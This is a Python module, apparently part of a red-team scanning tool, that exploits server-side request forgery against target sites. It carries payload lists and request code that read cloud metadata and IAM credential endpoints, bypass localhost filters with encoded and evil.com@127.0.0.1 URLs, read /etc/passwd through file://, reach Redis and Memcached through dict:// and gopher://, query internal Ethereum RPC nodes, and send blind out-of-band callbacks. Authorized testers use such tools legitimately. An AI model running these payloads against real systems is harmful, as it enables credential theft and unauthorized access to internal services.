#!/usr/bin/env python3
"""
ssrf.py - SSRF (Server-Side Request Forgery) Attack Module

Covers:
- Blind SSRF via OOB (DNS/HTTP callback)
- Local metadata endpoint probing (AWS, GCP, Azure, Digital Ocean)
- Internal network pivoting via SSRF
- Protocol smuggling (file://, dict://, gopher://, ftp://)
- URL parser confusion / bypass techniques
- DeFi-specific: RPC endpoint SSRF
"""

import requests
import uuid
import re
import sys
import json
from urllib.parse import urljoin, urlparse, quote
from typing import List, Dict

requests.packages.urllib3.disable_warnings()

FINDINGS = []

def finding(severity, title, url, payload, evidence=""):
    f = {
        "module": "ssrf",
        "severity": severity,
        "title": title,
        "url": url,
        "payload": payload,
        "evidence": evidence
    }
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m", "MEDIUM": "\033[0;33m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   URL: {url}")
    print(f"   Payload: {payload[:100]}")
    if evidence:
        print(f"   Evidence: {evidence[:200]}")


# ─────────────────────────────────────────────────────────
# Cloud Metadata Endpoints
# ─────────────────────────────────────────────────────────

METADATA_TARGETS = {
    "AWS IMDSv1":          "http://169.254.169.254/latest/meta-data/",
    "AWS IMDSv1 creds":    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "AWS IMDSv2 token":    "http://169.254.169.254/latest/api/token",
    "GCP metadata":        "http://metadata.google.internal/computeMetadata/v1/",
    "Azure IMDS":          "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "DigitalOcean":        "http://169.254.169.254/metadata/v1/",
    "Oracle Cloud":        "http://169.254.169.254/opc/v1/instance/",
    "Alibaba Cloud":       "http://100.100.100.200/latest/meta-data/",
    "Kubernetes API":      "https://kubernetes.default.svc/api/",
    "Docker socket":       "http://localhost:2375/containers/json",
    "Localhost admin":     "http://127.0.0.1:8080/admin",
    "Localhost admin 2":   "http://localhost/admin",
}

# SSRF bypass techniques for 127.0.0.1
LOCALHOST_BYPASSES = [
    "http://127.0.0.1",
    "http://localhost",
    "http://[::1]",
    "http://0.0.0.0",
    "http://0177.0.0.1",        # octal
    "http://2130706433",        # decimal
    "http://0x7f000001",        # hex
    "http://127.1",
    "http://127.0.1",
    "http://①②⑦.⓪.⓪.①",    # unicode
    "http://localhost.evil.com@127.0.0.1",
    "http://evil.com#@127.0.0.1",
]

# Common URL parameters used for SSRF
SSRF_PARAMS = [
    "url", "URL", "uri", "URI", "path", "dest", "destination",
    "redirect", "redirect_url", "redirect_uri", "next", "return",
    "returnTo", "return_to", "returnURL", "return_url",
    "image", "img", "image_url", "picture", "photo", "avatar",
    "callback", "webhook", "hook", "proxy", "fetch",
    "load", "open", "file", "document", "page", "link",
    "src", "source", "href", "ref", "referrer",
    "api", "api_url", "endpoint", "service", "backend",
]


def test_ssrf_param(base_url: str, param: str, payload: str, session: requests.Session, label=""):
    """Test a single URL parameter for SSRF."""
    test_url = f"{base_url}?{param}={quote(payload)}"
    try:
        r = session.get(test_url, verify=False, timeout=10, allow_redirects=True)
        body = r.text.lower()

        # Cloud metadata indicators
        indicators = [
            "ami-id", "instance-id", "iam/security-credentials",  # AWS
            "computeMetadata", "serviceAccounts",                       # GCP
            "subscriptionId", "resourceGroupName",                      # Azure
            "ami-id", "metadata.google.internal",
        ]
        for ind in indicators:
            if ind.lower() in body:
                finding("CRITICAL", f"SSRF → Cloud metadata leak via {param}",
                        test_url, payload,
                        f"Indicator '{ind}' found in response: {r.text[:300]}")
                return True

        # Local service indicators
        if any(x in body for x in ["localhost", "127.0.0.1", "internal", "admin"]):
            if r.status_code == 200:
                finding("HIGH", f"SSRF → Internal service response via {param}",
                        test_url, payload, r.text[:300])
                return True

    except requests.exceptions.ConnectionError:
        pass
    except Exception as e:
        pass
    return False


def probe_metadata_endpoints(base_url: str, params: List[str], session: requests.Session):
    """Probe all cloud metadata endpoints via identified SSRF params."""
    print(f"\033[1;35m[*] SSRF metadata probe on {base_url}\033[0m")
    for name, meta_url in METADATA_TARGETS.items():
        for param in params:
            if test_ssrf_param(base_url, param, meta_url, session, label=name):
                break  # found one, move on


def probe_localhost_bypass(base_url: str, params: List[str],
                           session: requests.Session):
    """Test localhost bypass techniques with differential suppression.

    The pre-differential version fired on ANY 200 with body > 50 bytes,
    which on an SPA (returns 200 for every path) means every request
    produces a finding. The differential sends the same shape request
    with a benign token as the injected value; if the benign response
    has the same body, the SPA is reflecting the URL — not bypassing.
    """
    from modules._differential import differential_probe

    for bypass in LOCALHOST_BYPASSES:
        for param in params[:5]:
            injected = f"{base_url}?{param}={quote(bypass + '/admin')}"
            control  = f"{base_url}?{param}={quote('ssrf-control-' + uuid.uuid4().hex[:8])}"
            diff = differential_probe(session, injected, control,
                                      tokens_to_strip=(bypass, "admin"))
            if diff is None:
                continue
            inj_body, ctl_body, delta = diff
            finding("HIGH", f"SSRF localhost bypass via {param}",
                    injected, bypass,
                    f"delta={delta} | injected[:200]={inj_body[:200]}")
def test_protocol_smuggling(base_url: str, params: List[str], session: requests.Session):
    """Test file://, dict://, gopher:// protocol handlers."""
    protocols = [
        "file:///etc/passwd",
        "file:///etc/hosts",
        "dict://localhost:6379/INFO",   # Redis
        "gopher://localhost:11211/_%0astats%0aquit",  # Memcached
        "sftp://localhost:22",
    ]
    for proto in protocols:
        for param in params[:3]:
            test_url = f"{base_url}?{param}={quote(proto)}"
            try:
                r = session.get(test_url, verify=False, timeout=8)
                body = r.text
                # Check for /etc/passwd content
                if "root:" in body or "nobody:" in body:
                    finding("CRITICAL", f"SSRF file:// LFI via {param}",
                            test_url, proto, body[:300])
                # Check for Redis info
                elif "redis_version" in body.lower():
                    finding("CRITICAL", f"SSRF dict:// Redis exposure via {param}",
                            test_url, proto, body[:200])
            except Exception:
                pass


def discover_ssrf_params(url: str, session: requests.Session) -> List[str]:
    """Find URL params in a page that might be SSRF vectors."""
    found = []
    try:
        r = session.get(url, verify=False, timeout=10)
        # Look in forms and links
        matches = re.findall(r'[?&]([a-zA-Z_\-]+)=(?:https?://|/)', r.text)
        found.extend(matches)

        # Look in JS
        js_matches = re.findall(r'["\']([a-zA-Z_]+)["\']:\s*["\']https?://', r.text)
        found.extend(js_matches)
    except Exception:
        pass

    # Add common SSRF params always
    found.extend(SSRF_PARAMS)
    return list(set(found))


# ─────────────────────────────────────────────────────────
# DeFi / Blockchain RPC SSRF
# ─────────────────────────────────────────────────────────

RPC_PAYLOADS = [
    '{"jsonrpc":"2.0","method":"eth_accounts","params":[],"id":1}',
    '{"jsonrpc":"2.0","method":"eth_getBalance","params":["0x0000000000000000000000000000000000000000","latest"],"id":1}',
    '{"jsonrpc":"2.0","method":"net_peerCount","params":[],"id":1}',
    '{"jsonrpc":"2.0","method":"eth_coinbase","params":[],"id":1}',
    '{"jsonrpc":"2.0","method":"personal_listAccounts","params":[],"id":1}',
    '{"jsonrpc":"2.0","method":"eth_sendRawTransaction","params":["0x"],"id":1}',
]

INTERNAL_RPC_TARGETS = [
    "http://127.0.0.1:8545",   # Hardhat / Ganache
    "http://127.0.0.1:7545",   # Truffle
    "http://127.0.0.1:8546",   # WebSocket port
    "http://localhost:8545",
    "http://10.0.0.1:8545",
]

def test_defi_rpc_ssrf(base_url: str, params: List[str], session: requests.Session):
    """Test for SSRF to internal Ethereum RPC nodes."""
    print(f"\033[1;35m[*] DeFi RPC SSRF probe on {base_url}\033[0m")
    for rpc_target in INTERNAL_RPC_TARGETS:
        for param in params[:5]:
            test_url = f"{base_url}?{param}={quote(rpc_target)}"
            try:
                r = session.get(test_url, verify=False, timeout=8)
                body = r.text
                if '"jsonrpc"' in body and '"id"' in body:
                    finding("CRITICAL", "SSRF → Internal Ethereum RPC node exposed",
                            test_url, rpc_target, body[:300])
            except Exception:
                pass

    # Also test POST-based proxy params
    for rpc_payload in RPC_PAYLOADS[:2]:
        for target in INTERNAL_RPC_TARGETS:
            try:
                # Some apps take rpc_url in body
                r = session.post(base_url, json={"rpc_url": target, "data": rpc_payload},
                                 verify=False, timeout=8)
                if '"jsonrpc"' in r.text and '"id"' in r.text:
                    finding("CRITICAL", "SSRF → RPC node via POST body rpc_url",
                            base_url, rpc_payload, r.text[:300])
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# OOB (Blind) SSRF via Burp Collaborator / interactsh
# ─────────────────────────────────────────────────────────

def generate_oob_payloads(oob_domain: str) -> List[str]:
    """Generate OOB callback payloads for blind SSRF detection."""
    return [
        f"http://{oob_domain}/ssrf-test",
        f"http://{oob_domain}:80/",
        f"https://{oob_domain}/",
        f"http://user:pass@{oob_domain}/",
        f"http://{oob_domain}#@127.0.0.1",
    ]

def test_blind_ssrf(base_url: str, params: List[str], oob_domain: str, session: requests.Session):
    """Send OOB payloads — confirm via your Burp/interactsh listener."""
    print(f"\033[1;35m[*] Blind SSRF → OOB domain: {oob_domain}\033[0m")
    payloads = generate_oob_payloads(oob_domain)
    for payload in payloads:
        for param in params:
            test_url = f"{base_url}?{param}={quote(payload)}"
            try:
                session.get(test_url, verify=False, timeout=5)
                # Can't confirm blind — remind user to check OOB listener
                print(f"   [>] Sent: {param}={payload[:60]}")
            except Exception:
                pass
    print(f"\033[0;33m[!] Check your OOB listener at {oob_domain} for DNS/HTTP hits\033[0m")


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], oob_domain: str = None):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})

    for target in targets:
        print(f"\n\033[1;35m[*] SSRF → {target}\033[0m")
        params = discover_ssrf_params(target, session)
        probe_metadata_endpoints(target, params, session)
        probe_localhost_bypass(target, params, session)
        test_protocol_smuggling(target, params, session)
        test_defi_rpc_ssrf(target, params, session)
        if oob_domain:
            test_blind_ssrf(target, params, oob_domain, session)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    oob = None  # Set to your interactsh/Burp Collaborator domain
    results = run(targets, oob)
    print(f"\n[+] {len(results)} findings")
    print(json.dumps(results, indent=2))
